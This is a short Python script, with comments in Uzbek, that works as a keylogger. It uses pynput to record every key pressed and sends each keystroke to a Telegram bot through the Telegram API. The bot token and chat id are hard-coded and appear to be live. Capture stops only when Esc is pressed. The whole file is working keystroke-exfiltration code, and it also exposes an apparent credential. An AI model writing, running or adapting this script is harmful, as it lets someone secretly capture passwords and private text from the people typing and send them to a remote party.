from pynput import keyboard
import requests
import time

# Telegram sozlamalari
bot_token = "5700223914:AAE9TvqAgjPOhFgZNF2YV_-BrxeJ5pvyuTY"
chat_id = "1082454723"

def send_telegram_message(message):
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    data = {"chat_id": chat_id, "text": message}
    try:
        requests.post(url, data=data)
    except Exception as e:
        print("Xatolik:", e)

# Keyboard monitoring
def on_press(key):
    try:
        char = key.char  # oddiy klavishlar
    except AttributeError:
        char = str(key)  # maxsus klavishlar (Shift, Esc va h.k.)

    print(f"Key pressed: {char}")
    send_telegram_message(f"Key pressed: {char}")
    time.sleep(0.1)  # juda tez yuborishdan saqlash uchun kichik kechikish

def on_release(key):
    if key == keyboard.Key.esc:
        send_telegram_message("Monitoring tugadi: Esc bosildi.")
        return False

# Monitoring boshlanishi
send_telegram_message("Keyboard monitoring ishga tushdi. Test boshlanishi.")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
